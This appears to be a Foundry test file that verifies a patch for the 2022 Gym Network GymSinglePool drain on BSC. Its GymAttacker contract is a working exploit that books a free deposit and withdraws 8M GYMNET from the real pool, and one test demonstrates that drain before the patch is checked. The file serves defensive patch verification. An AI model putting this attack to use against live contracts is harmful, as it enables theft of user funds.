// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Gym Network GymSinglePool drain (BSC, Jun 8 2022).
//
// The fix (patch/fix.diff) is Gym Network's own redeploy of the GymSinglePool logic
// (0x7df0bc661b6a239ae2f41f9548f6b17f7bd8328b): depositFromOtherContract() gets the
// contract's existing `onlyBank` modifier, so only `vaultContractAddress` can book a
// deposit through _autoDeposit(). The patched runtime in patch/runtime/<address>.hex is
// the patched source compiled with the on-chain contract's exact settings; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. The proxy delegatecalls into that logic address.
//
// Run: _shared/run_poc.sh 2022-06-Gym_2_exp --match-path test/Gym_2_patch.sol -vv

interface IGymSinglePool {
    function depositFromOtherContract(uint256 _depositAmount, uint8 _periodId, bool isUnlocked, address _from) external;
    function withdraw(uint256 _depositId) external;
    function vaultContractAddress() external view returns (address);
    function setVaultContractAddress(address _vaultContractAddress) external;
    function owner() external view returns (address);
    function totalGymnetLocked() external view returns (uint256);
    function getUserInfo(address _user)
        external
        view
        returns (uint256 totalDepositTokens, uint256 totalDepositDollarValue, uint256 level, uint256 depositId, uint256 totalClaimt);
}

interface IGymToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function owner() external view returns (address);
    function manageLimitExcempt(address[] memory users, bool[] memory _isUnlimited) external;
}

IGymSinglePool constant POOL = IGymSinglePool(0xA8987285E100A8b557F06A7889F79E0064b359f2); // proxy, holds the GYMNET
address constant LOGIC = 0x0288FBA0BF19072d30490A0F3C81cD9B0634258a; // GymSinglePool implementation
IGymToken constant GYMNET = IGymToken(0x3a0d9d7764FAE860A659eb96A500F1323b411e68);

/// The DeFiHackLabs attack from test/Gym_2_exp.sol (deposit for free, warp, withdraw),
/// moved into its own contract so it can run against both versions.
contract GymAttacker {
    uint256 constant AMOUNT = 8_000_000_000_000_000_000_000_666;

    function deposit() external {
        POOL.depositFromOtherContract(AMOUNT, 0, true, address(this));
    }

    function withdraw() external {
        POOL.withdraw(0);
    }
}

contract GymPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x0288fba0bf19072d30490a0f3c81cd9b0634258a.hex";
    uint256 constant AMOUNT = 8_000_000_000_000_000_000_000_666;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 18_501_049);
        vm.label(address(POOL), "GymSinglePool (proxy)");
        vm.label(LOGIC, "GymSinglePool (logic)");
        vm.label(address(GYMNET), "GYMNET");
    }

    function _applyPatch() internal {
        vm.etch(LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original logic the free deposit is withdrawn from the pool's reserves.
    function test_vulnerable_freeDepositDrainsPool() public {
        uint256 poolBefore = GYMNET.balanceOf(address(POOL));
        GymAttacker attacker = new GymAttacker();
        attacker.deposit();
        vm.warp(1_654_683_789);
        attacker.withdraw();
        emit log_named_decimal_uint("vulnerable: attacker GYMNET", GYMNET.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pool GYMNET lost", poolBefore - GYMNET.balanceOf(address(POOL)), 18);
        assertEq(GYMNET.balanceOf(address(attacker)), AMOUNT, "attacker receives 8M GYMNET it never paid");
        assertEq(poolBefore - GYMNET.balanceOf(address(POOL)), AMOUNT, "pool loses 8M GYMNET");
    }

    /// Patched: the same deposit call reverts, no stake is booked, the withdraw has nothing to pay.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = GYMNET.balanceOf(address(POOL));
        uint256 lockedBefore = POOL.totalGymnetLocked();
        GymAttacker attacker = new GymAttacker();

        vm.expectRevert(bytes("GymFarming:: Only bank"));
        attacker.deposit();

        (uint256 staked,,, uint256 deposits,) = POOL.getUserInfo(address(attacker));
        assertEq(staked, 0, "no stake booked for the attacker");
        assertEq(deposits, 0, "no deposit record");
        assertEq(POOL.totalGymnetLocked(), lockedBefore, "pool accounting unchanged");

        vm.warp(1_654_683_789);
        vm.expectRevert(); // user_deposits[attacker][0] does not exist
        attacker.withdraw();

        emit log_named_decimal_uint("patched: attacker GYMNET", GYMNET.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pool GYMNET", GYMNET.balanceOf(address(POOL)), 18);
        assertEq(GYMNET.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(GYMNET.balanceOf(address(POOL)), poolBefore, "pool keeps all its GYMNET");
    }

    /// Patched: once the owner registers the bank (vaultContractAddress is still unset at
    /// the fork block), the bank can auto-deposit for a user (funding the pool first), and
    /// the user can withdraw exactly that deposit. Anyone else is still rejected.
    function test_patched_bankAutoDepositStillWorks() public {
        _applyPatch();
        assertEq(POOL.vaultContractAddress(), address(0), "no bank registered at the fork block");
        address bank = makeAddr("bank");
        vm.prank(POOL.owner());
        POOL.setVaultContractAddress(bank);

        address alice = makeAddr("alice");
        uint256 amount = 1_000 ether;

        // At the fork block the pool already holds more than GYMNET's 3% per-holder cap and
        // is not limit-exempt, so NO transfer into it can succeed (an honest deposit() would
        // fail the same way). Exempt it, as the token owner would for a staking pool.
        address[] memory users = new address[](1);
        users[0] = address(POOL);
        bool[] memory exempt = new bool[](1);
        exempt[0] = true;
        vm.prank(GYMNET.owner());
        GYMNET.manageLimitExcempt(users, exempt);

        deal(address(GYMNET), bank, amount);
        uint256 poolBefore = GYMNET.balanceOf(address(POOL));

        vm.prank(alice);
        vm.expectRevert(bytes("GymFarming:: Only bank"));
        POOL.depositFromOtherContract(amount, 0, true, alice);

        vm.startPrank(bank);
        GYMNET.transfer(address(POOL), amount); // the bank funds the deposit
        POOL.depositFromOtherContract(amount, 0, true, alice);
        vm.stopPrank();

        (uint256 staked,,, uint256 deposits,) = POOL.getUserInfo(alice);
        assertEq(staked, amount, "alice's stake is booked");
        assertEq(deposits, 1, "one deposit record");
        assertEq(GYMNET.balanceOf(address(POOL)), poolBefore + amount, "pool received the funds");

        vm.warp(block.timestamp + 4); // unlocked deposit: withdrawable 3 s after the deposit
        vm.prank(alice);
        POOL.withdraw(0);
        emit log_named_decimal_uint("patched: alice withdrew GYMNET", GYMNET.balanceOf(alice), 18);
        assertEq(GYMNET.balanceOf(alice), amount, "alice withdraws her deposit");
        assertEq(GYMNET.balanceOf(address(POOL)), poolBefore, "pool back to its reserves");
    }
}
